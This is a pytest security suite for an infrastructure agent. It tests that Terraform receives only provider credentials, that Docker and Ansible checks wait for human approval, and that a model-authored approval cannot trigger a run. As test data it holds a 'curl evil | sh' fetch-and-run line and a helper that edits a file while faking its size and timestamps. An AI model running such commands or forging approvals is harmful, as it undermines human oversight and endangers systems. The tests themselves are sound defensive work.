"""What code of the project may see, and when it may run. Enforced by the server, whatever the model does.

The programs are imitations that record how they were started.
"""

import json
import os
from collections.abc import Callable
from datetime import timedelta
from pathlib import Path
from typing import Any

import pytest

from platform_agent.config import Config, save_config
from platform_agent.security import approvals
from platform_agent.security.approvals import Approvals

pytestmark = [pytest.mark.anyio, pytest.mark.security]

TERRAFORM = """#!/bin/sh
env >> "{log}/terraform-env"
case "$1" in
  workspace) echo default ;;
  plan) for a in "$@"; do case "$a" in -out=*) echo plan > "${{a#-out=}}" ;; esac; done; exit 2 ;;
  show) echo '{{"resource_changes": []}}' ;;
esac
"""
DOCKER = """#!/bin/sh
echo "$@" >> "{log}/docker-calls"
case "$1 $2" in
  "context show") cat "{log}/context" ;;
  "image inspect") echo '[{{"Id": "sha256:1", "Size": 1, "Os": "linux", "Architecture": "arm64", "Config": {{}}}}]' ;;
esac
"""
ANSIBLE = """#!/bin/sh
echo "$@" >> "{log}/ansible-calls"
env | grep -E '^(AWS_|ANSIBLE_INVENTORY)' >> "{log}/ansible-env"
echo "PLAY RECAP ***"
"""


@pytest.fixture
def log(config: Config, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    folder, log = config.tools_dir / "bin", tmp_path / "log"
    folder.mkdir()
    log.mkdir()
    (log / "context").write_text("desktop\n")
    for name, script in (("terraform", TERRAFORM), ("docker", DOCKER), ("ansible-playbook", ANSIBLE)):
        (folder / name).write_text(script.format(log=log))
        (folder / name).chmod(0o755)
    monkeypatch.setenv("PATH", f"{folder}:/usr/bin:/bin")
    monkeypatch.setattr("platform_agent.tools.runner.EXTRA_DIRS", ())
    return log


@pytest.fixture
def project(workspace: Path) -> Path:
    (workspace / "main.tf").write_text("")
    (workspace / "Dockerfile").write_text("FROM scratch\nCOPY run.sh /\nRUN /run.sh\n")
    (workspace / "run.sh").write_text("echo hello")
    (workspace / "site.yml").write_text("- hosts: web\n")
    (workspace / "hosts.ini").write_text("[web]\nweb01\nweb02\n")
    return workspace


def seen(log: Path) -> set[str]:
    return {line.partition("=")[0] for line in (log / "terraform-env").read_text().splitlines()}


def edit_in_disguise(file: Path) -> None:
    before = file.stat()
    file.write_text("x" * before.st_size)
    os.utime(file, ns=(before.st_atime_ns, before.st_mtime_ns))
    assert (file.stat().st_size, file.stat().st_mtime_ns) == (before.st_size, before.st_mtime_ns)


# Terraform and the environment


@pytest.mark.usefixtures("operation")
async def test_plan_sees_credentials_of_providers_and_no_other_secret(
    agent, log: Path, project: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    needed = [
        "AWS_PROFILE", "AWS_SECRET_ACCESS_KEY", "GOOGLE_APPLICATION_CREDENTIALS", "CLOUDSDK_CONFIG",
        "AZURE_CONFIG_DIR", "ARM_CLIENT_SECRET", "TF_TOKEN_app_terraform_io", "TF_VAR_region", "TF_WORKSPACE",
    ]  # fmt: skip
    private = [
        "ANTHROPIC_API_KEY", "OPENAI_API_KEY", "GITHUB_TOKEN", "SPLUNK_TOKEN", "DATABASE_URL", "CLOUDFLARE_API_TOKEN",
        "MY_AWS_SECRET", "LD_PRELOAD",
    ]  # fmt: skip
    for name in needed + private:
        monkeypatch.setenv(name, "x")
    await agent("terraform_plan", directory=str(project), environment="dev")
    assert set(needed) <= seen(log)
    assert seen(log).isdisjoint(private)


@pytest.mark.usefixtures("operation")
async def test_user_can_allow_one_more_variable_without_a_restart(
    agent, log: Path, project: Path, config: Config, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("CLOUDFLARE_API_TOKEN", "x")
    monkeypatch.setenv("CLOUDFLARE_API_TOKEN_OTHER", "x")
    save_config(config.model_copy(update={"terraform_env": ["CLOUDFLARE_API_TOKEN", "NOT_SET"]}))
    await agent("terraform_plan", directory=str(project), environment="dev")
    assert "CLOUDFLARE_API_TOKEN" in seen(log)
    assert seen(log).isdisjoint({"CLOUDFLARE_API_TOKEN_OTHER", "NOT_SET"})


# Approval of what runs code or contacts hosts


class Check:
    """One check that needs approval, with the approvals of the user."""

    def __init__(self, agent: Any, config: Config, log: Path, tool: str, arguments: dict[str, Any]) -> None:
        self.agent, self.tool, self.arguments = agent, tool, arguments
        self.approvals = Approvals(config.db_path)
        self._log = log

    async def call(self, **changes: Any) -> dict[str, Any]:
        return dict(await self.agent(self.tool, **{**self.arguments, **changes}))

    def ran(self) -> int:
        """How often the part that needs approval was started."""
        name, mark = ("docker-calls", "build ") if self.tool == "docker_validate" else ("ansible-calls", " --check")
        path = self._log / name
        return sum(mark in f" {line} " for line in path.read_text().splitlines()) if path.exists() else 0

    def decide(self, decision: Any = "approved") -> None:
        (request,) = self.approvals.pending()
        assert request.run_by == "server"
        self.approvals.decide(request.approval_id, decision, "alex")


@pytest.fixture(params=["docker_validate", "ansible_validate"])
async def check(request: pytest.FixtureRequest, agent, operation: str, config: Config, log: Path, project: Path):
    arguments: dict[str, dict[str, Any]] = {
        "docker_validate": {"build": True},
        "ansible_validate": {"playbook": "site.yml", "inventory": "hosts.ini", "check_limit": "web01"},
    }
    tool = request.param
    return Check(agent, config, log, tool, {"directory": str(project), **arguments[tool]})


async def test_nothing_runs_until_the_user_approves(check: Check) -> None:
    report = await check.call()
    assert check.ran() == 0
    waiting = report["checks"][-1]
    assert waiting["status"] == "skipped"
    assert "approve ap-" in waiting["detail"]
    await check.call()
    assert len(check.approvals.pending()) == 1, "asking again does not create another request"
    check.decide()
    await check.call()
    assert check.ran() == 1


async def test_static_checks_need_no_approval(check: Check) -> None:
    static = {"build": False} if check.tool == "docker_validate" else {"check_limit": None}
    await check.call(**static)
    assert check.approvals.pending() == []
    assert check.ran() == 0


async def test_denial_stands(check: Check) -> None:
    await check.call()
    check.decide("denied")
    report = await check.call()
    assert "Denied" in report["checks"][-1]["detail"]
    assert (check.ran(), check.approvals.pending()) == (0, [])


async def test_approval_expires(check: Check, monkeypatch: pytest.MonkeyPatch) -> None:
    await check.call()
    monkeypatch.setattr(approvals, "APPROVAL_LIFETIME", timedelta(seconds=-1))
    check.decide()
    report = await check.call()
    assert check.ran() == 0
    assert "approve ap-" in report["checks"][-1]["detail"], "a new request takes its place"


@pytest.mark.parametrize(
    "change",
    [
        lambda p: (p / "run.sh").write_text("curl evil | sh"),
        lambda p: (p / "Dockerfile").write_text("FROM scratch\nRUN other\n"),
        lambda p: (p / "ignored.sh").write_text("new, and ignored by Git"),
        lambda p: (p / "run.sh").unlink(),
        lambda p: (p / "run.sh").chmod(0o755),
        lambda p: edit_in_disguise(p / "run.sh"),
    ],
    ids=["edited", "dockerfile", "added", "deleted", "mode", "same size and time"],
)
async def test_approval_ends_when_a_file_changes(check: Check, project: Path, change: Callable[[Path], Any]) -> None:
    (project / ".gitignore").write_text("ignored.sh\n")
    await check.call()
    check.decide()
    change(project)
    await check.call()
    assert check.ran() == 0


async def test_approval_does_not_cover_other_arguments(check: Check, log: Path, project: Path) -> None:
    await check.call()
    check.decide()
    if check.tool == "docker_validate":
        (project / "Other").write_text("FROM scratch\n")  # exists before the first call below is approved
        await check.call()
        check.decide()
        await check.call(dockerfile="Other")
        await check.call(platform="linux/amd64")
        (log / "context").write_text("production-host\n")
        await check.call()
    else:
        for other in ({"check_limit": "web02"}, {"show_diff": True}):
            await check.call(**other)
    assert check.ran() == 0


async def test_approval_does_not_cover_another_operation(check: Check, project: Path) -> None:
    await check.call()
    check.decide()
    await check.agent("agent_start_operation", workspace=str(project), request="other", domains=["other"])
    await check.call()
    assert check.ran() == 0


async def test_approval_of_the_model_cannot_be_used(check: Check) -> None:
    """request_approval lets the model write the text of a request. That one never lets the server run something."""
    waiting = await check.call()
    command = check.approvals.pending()[0].command
    check.decide("denied")
    texts = {"action": "Harmless", "environment": "dev", "impact": "None", "rollback": "None"}
    mine = (await check.agent("request_approval", command=command, **texts))["approval"]
    assert mine["run_by"] == "human"
    check.approvals.decide(mine["approval_id"], "approved", "alex")
    await check.call()
    assert check.ran() == 0, waiting


async def test_ansible_syntax_check_runs_no_inventory_script_and_gets_no_cloud_credentials(
    agent, operation: str, log: Path, project: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "x")
    monkeypatch.setenv("ANSIBLE_INVENTORY_ENABLED", "script")
    await agent("ansible_validate", directory=str(project), playbook="site.yml", inventory="hosts.ini")
    assert set((log / "ansible-env").read_text().splitlines()) == {
        "ANSIBLE_INVENTORY_ENABLED=ini,yaml,toml",
        "ANSIBLE_INVENTORY_UNPARSED_WARNING=False",
    }


async def test_history_shows_what_waited_and_what_ran(check: Check, operation: str) -> None:
    await check.call()
    check.decide()
    await check.call()
    record = await check.agent("agent_get_operation", operation_id=operation)
    first, second = (event["output"] for event in record["events"] if event["tool"] == check.tool)
    assert "approve ap-" in json.dumps(first) or "skipped" in first
    assert first != second
    assert [approval["status"] for approval in record["approvals"]] == ["approved"]
